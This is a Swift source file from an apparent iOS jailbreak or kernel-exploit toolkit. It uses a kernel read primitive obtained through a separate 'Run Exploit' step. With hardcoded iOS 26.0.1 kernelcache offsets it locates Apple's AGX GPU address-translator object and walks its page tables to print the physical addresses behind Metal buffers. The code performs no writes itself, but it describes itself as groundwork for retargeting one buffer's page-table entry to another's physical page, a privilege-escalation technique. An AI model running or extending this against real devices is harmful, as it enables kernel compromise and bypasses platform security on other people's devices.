import Foundation
import Metal

/// Read-only AGXUAT page-table probe.
///
/// Finds the live `AGXUnifiedAddressTranslator` singleton in `com.apple.AGXG15P`
/// and walks its L1/L2/L3 tables for the GPU virtual address of two 16 KB Metal
/// buffers. It prints the L3 PTE, its output physical address and the valid
/// bits. It never writes a PTE.
///
/// Static addresses are from the iOS 26.0.1 (23A355) kernelcache AGX kext and
/// are slid at runtime with `kernel_slide` (kernel_base - 0xfffffff007004000):
///
///   AGXUnifiedAddressTranslator class size      0x498
///   gAGXUnifiedAddressTranslator (singleton)    0xfffffff00ab0d388
///   instance vtable address point               0xfffffff007b1e840 (PAC-signed)
///   fGartTables                                 this + 0x28, stride 0x90
///   encodedDummyPTE                             this + 0xb0
///   L1 / L2 ptrs / L3 ptrs                      entry + 0x08 / +0x18 / +0x30
///
/// VA split: page 16 KB, ttbr=bit39, pc=(>>36)&7, pd=(>>25)&0x7ff,
/// pt=(>>14)&0x7ff. PTE output-address mask is 0x000003ffffffc000; the
/// non-output bits are 0xfffffc0000003fff.
final class AGXUATProbe {
    private enum K {
        static let translatorSingleton: UInt64 = 0xfffffff00ab0d388
        static let translatorVTable: UInt64  = 0xfffffff007b1e840
        static let ptrMask: UInt64           = 0x0000_ffff_ffff_ffff
        static let outMask: UInt64           = 0x0000_03ff_ffff_c000
        static let pageSize: UInt64          = 0x4000
        static let pageMask: UInt64          = 0x3fff
        static let gartOff: UInt64           = 0x28
        static let gartStride: UInt64        = 0x90
        static let dummyPTEOff: UInt64       = 0xb0
        static let l1Off: UInt64             = 0x08
        static let l2PtrsOff: UInt64         = 0x18
        static let l3PtrsOff: UInt64         = 0x30
        static let initializedByteOff: UInt64 = 0x160
        static let markerA: UInt32           = 0xA6C0FFEE
        static let markerB: UInt32           = 0xB6C0FFEE
    }

    private struct PTEInfo {
        var va: UInt64 = 0
        var ttbr: UInt64 = 0
        var pc: UInt64 = 0
        var pd: UInt64 = 0
        var pt: UInt64 = 0
        var entry: UInt64 = 0
        var l1ptr: UInt64 = 0
        var l1e: UInt64 = 0
        var l2ptrs: UInt64 = 0
        var l2: UInt64 = 0
        var l2e: UInt64 = 0
        var l3ptrs: UInt64 = 0
        var l3tab: UInt64 = 0
        var l3: UInt64 = 0
        var pte: UInt64 = 0
        var dummy: UInt64 = 0

        var outPA: UInt64 { pte & K.outMask }
        var valid: Bool { (pte & 1) != 0 }
        var aligned: Bool { (outPA & K.pageMask) == 0 }
        var plausible: Bool { outPA != 0 && outPA < 0x10_0000_0000 }
        var mapped: Bool { pte != dummy && outPA != 0 }
    }

    private let emit: (String) -> Void

    init(emit: @escaping (String) -> Void) {
        self.emit = emit
    }

    // MARK: - public entry

    /// Runs synchronously on the caller's queue. Call from a background queue:
    /// every kernel read blocks.
    func run() {
        emit("AGXUAT probe (READ-ONLY, no PTE writes)")

        guard laramgr.shared.dsready else {
            emit("ERROR: KRW not ready — tap Run Exploit first")
            return
        }

        let kernbase = ds_get_kernel_base()
        let slide = ds_get_kernel_slide()
        emit(String(format: "kernbase=0x%llx slide=0x%llx", kernbase, slide))

        guard let dev = MTLCreateSystemDefaultDevice() else {
            emit("ERROR: no Metal device")
            return
        }
        emit("metal: \(dev.name)")

        guard let queue = dev.makeCommandQueue() else {
            emit("ERROR: no Metal command queue")
            return
        }
        guard let lib = try? dev.makeLibrary(URL: URL(fileURLWithPath: metallibPath())),
              let fn = lib.makeFunction(name: "agxuat_touch"),
              let pso = try? dev.makeComputePipelineState(function: fn) else {
            emit("ERROR: cannot build agxuat_touch pipeline (\(metallibPath()))")
            return
        }

        guard let a = makeBuffer(dev: dev, marker: K.markerA),
              let b = makeBuffer(dev: dev, marker: K.markerB) else {
            emit("ERROR: MTLBuffer allocation failed")
            return
        }

        let vaA = a.gpuAddress
        let vaB = b.gpuAddress
        emit(String(format: "buffer A va=0x%llx len=%llu", vaA, K.pageSize))
        emit(String(format: "buffer B va=0x%llx len=%llu", vaB, K.pageSize))

        // Force the GPU to walk both VAs once so the driver installs the
        // mappings and the translator singleton is initialized.
        if !touch(a, value: K.markerA, queue: queue, pso: pso) {
            emit("WARN: touch A did not complete")
        }
        if !touch(b, value: K.markerB, queue: queue, pso: pso) {
            emit("WARN: touch B did not complete")
        }
        emit(String(format: "CPU read-back A[0]=0x%08x B[0]=0x%08x",
                    a.contents().load(as: UInt32.self),
                    b.contents().load(as: UInt32.self)))

        // The AGX device init calls the singleton getter and stores the
        // translator at AGXUnifiedAddressTranslator::gShared.
        let globalAddr = K.translatorSingleton &+ slide
        var translator = kread64(globalAddr)
        if translator == 0 {
            usleep(100_000)
            translator = kread64(globalAddr)
        }
        emit(String(format: "translator global @0x%llx = 0x%llx", globalAddr, translator))
        guard translator != 0 else {
            emit("ERROR: singleton is NULL — AGX translator may not be initialized")
            emit("VERDICT: PROBE INCOMPLETE (no object; no writes)")
            return
        }
        guard isKernelPtr(translator) else {
            emit(String(format: "ERROR: translator 0x%llx is not a kernel pointer", translator))
            emit("VERDICT: PROBE INCOMPLETE (bad object; no writes)")
            return
        }

        let rawVptr = kread64(translator)
        let masked = rawVptr & K.ptrMask
        let expected = K.translatorVTable & K.ptrMask
        let vptrOK = (masked == expected)
        emit(String(format: "vptr raw=0x%llx masked=0x%llx expect=0x%llx %@",
                    rawVptr, masked, expected, vptrOK ? "MATCH" : "MISMATCH"))

        let initByte = kread8(translator &+ K.initializedByteOff)
        let dummy = kread64(translator &+ K.dummyPTEOff)
        emit(String(format: "obj+0x160 init=%u dummyPTE(+0xb0)=0x%llx", UInt32(initByte), dummy))

        guard vptrOK else {
            emit("ERROR: object is not AGXUnifiedAddressTranslator — refusing to walk")
            emit("VERDICT: PROBE INCOMPLETE (wrong object; no writes)")
            return
        }

        let infoA = walk("A", translator: translator, va: vaA)
        let infoB = walk("B", translator: translator, va: vaB)

        if let ia = infoA, let ib = infoB, ia.mapped, ib.mapped {
            emit(String(format: "VERDICT: PTE READ OK — A PA=0x%llx B PA=0x%llx",
                        ia.outPA, ib.outPA))
            emit("Next: A.PTE -> B.PA retarget (not performed; read-only run)")
        } else if infoA != nil || infoB != nil {
            emit("VERDICT: PTE CHAIN READ, but one or both buffers are not mapped")
            emit("Next: confirm buffer residency before any retarget")
        } else {
            emit("VERDICT: PROBE FAILED — L1/L2/L3 chain not walkable")
        }
        emit("READ-ONLY: no PTE was modified")
    }

    // MARK: - Metal

    private func metallibPath() -> String {
        let dir = Bundle.main.privateFrameworksPath
            ?? (Bundle.main.bundlePath + "/Frameworks")
        return dir + "/gpuworker.metallib"
    }

    private func makeBuffer(dev: MTLDevice, marker: UInt32) -> MTLBuffer? {
        let len = Int(K.pageSize)
        guard let buf = dev.makeBuffer(length: len, options: .storageModeShared) else {
            return nil
        }
        let words = buf.contents().bindMemory(to: UInt32.self, capacity: len / 4)
        for i in 0..<(len / 4) {
            words[i] = marker
        }
        return buf
    }

    private func touch(_ buffer: MTLBuffer, value: UInt32,
                       queue: MTLCommandQueue, pso: MTLComputePipelineState) -> Bool {
        guard let cb = queue.makeCommandBuffer(),
              let enc = cb.makeComputeCommandEncoder() else {
            return false
        }
        enc.setComputePipelineState(pso)
        enc.setBuffer(buffer, offset: 0, index: 0)
        var v = value
        withUnsafeBytes(of: &v) { raw in
            enc.setBytes(raw.baseAddress!, length: MemoryLayout<UInt32>.size, index: 1)
        }
        enc.dispatchThreadgroups(MTLSize(width: 1, height: 1, depth: 1),
                                 threadsPerThreadgroup: MTLSize(width: 1, height: 1, depth: 1))
        enc.endEncoding()
        cb.commit()
        cb.waitUntilCompleted()
        return cb.status == .completed
    }

    // MARK: - kernel read / walk

    private func kread64(_ address: UInt64) -> UInt64 {
        ds_kread64(address)
    }

    private func kread8(_ address: UInt64) -> UInt8 {
        ds_kread8(address)
    }

    private func isKernelPtr(_ value: UInt64) -> Bool {
        value != 0 && (value & 0xffff_0000_0000_0000) == 0xffff_0000_0000_0000
    }

    private func hex(_ value: UInt64) -> String {
        String(format: "0x%llx", value)
    }

    private func walk(_ tag: String, translator: UInt64, va: UInt64) -> PTEInfo? {
        var info = PTEInfo()
        info.va = va
        info.ttbr = (va >> 39) & 1
        info.pc = (va >> 36) & 7
        info.pd = (va >> 25) & 0x7ff
        info.pt = (va >> 14) & 0x7ff
        info.entry = translator &+ K.gartOff &+ (info.ttbr &* K.gartStride)
        emit(String(format: "%@: va=%@ off=%@ ttbr=%llu pc=%llu pd=%llu pt=%llu",
                    tag, hex(va), hex(va & K.pageMask),
                    info.ttbr, info.pc, info.pd, info.pt))
        emit(String(format: "%@: entry=%@", tag, hex(info.entry)))

        info.l1ptr = kread64(info.entry &+ K.l1Off)
        guard isKernelPtr(info.l1ptr) else {
            emit(String(format: "%@: ABORT l1ptr=%@ not canonical", tag, hex(info.l1ptr)))
            return nil
        }
        info.l1e = kread64(info.l1ptr &+ (info.pc &* 8))
        emit(String(format: "%@: l1=%@ l1[pc]=%@", tag, hex(info.l1ptr), hex(info.l1e)))
        guard (info.l1e & 1) != 0 else {
            emit(String(format: "%@: ABORT L1[%llu] invalid", tag, info.pc))
            return nil
        }

        info.l2ptrs = kread64(info.entry &+ K.l2PtrsOff)
        guard isKernelPtr(info.l2ptrs) else {
            emit(String(format: "%@: ABORT l2ptrs=%@ not canonical", tag, hex(info.l2ptrs)))
            return nil
        }
        info.l2 = kread64(info.l2ptrs &+ (info.pc &* 8))
        guard isKernelPtr(info.l2) else {
            emit(String(format: "%@: ABORT l2=%@ not canonical", tag, hex(info.l2)))
            return nil
        }
        info.l2e = kread64(info.l2 &+ (info.pd &* 8))
        emit(String(format: "%@: l2ptrs=%@ l2=%@ l2[pd]=%@",
                    tag, hex(info.l2ptrs), hex(info.l2), hex(info.l2e)))
        guard (info.l2e & 1) != 0 else {
            emit(String(format: "%@: ABORT L2[%llu] invalid", tag, info.pd))
            return nil
        }

        info.l3ptrs = kread64(info.entry &+ K.l3PtrsOff)
        guard isKernelPtr(info.l3ptrs) else {
            emit(String(format: "%@: ABORT l3ptrs=%@ not canonical", tag, hex(info.l3ptrs)))
            return nil
        }
        info.l3tab = kread64(info.l3ptrs &+ (info.pc &* 8))
        guard isKernelPtr(info.l3tab) else {
            emit(String(format: "%@: ABORT l3tab=%@ not canonical", tag, hex(info.l3tab)))
            return nil
        }
        info.l3 = kread64(info.l3tab &+ (info.pd &* 8))
        guard isKernelPtr(info.l3) else {
            emit(String(format: "%@: ABORT l3=%@ not canonical", tag, hex(info.l3)))
            return nil
        }
        info.pte = kread64(info.l3 &+ (info.pt &* 8))
        info.dummy = kread64(translator &+ K.dummyPTEOff)

        emit(String(format: "%@: l3ptrs=%@ l3tab=%@ l3=%@", tag,
                    hex(info.l3ptrs), hex(info.l3tab), hex(info.l3)))
        emit(String(format: "%@: pte=%@ dummy=%@ valid=%u mapped=%@",
                    tag, hex(info.pte), hex(info.dummy),
                    info.valid ? 1 : 0, info.mapped ? "yes" : "no"))
        emit(String(format: "%@: outPA=%@ aligned=%u plausible=%u (pte&nonmask=%@)",
                    tag, hex(info.outPA), info.aligned ? 1 : 0, info.plausible ? 1 : 0,
                    hex(info.pte & 0xffff_fc00_0000_3fff)))
        return info
    }
}
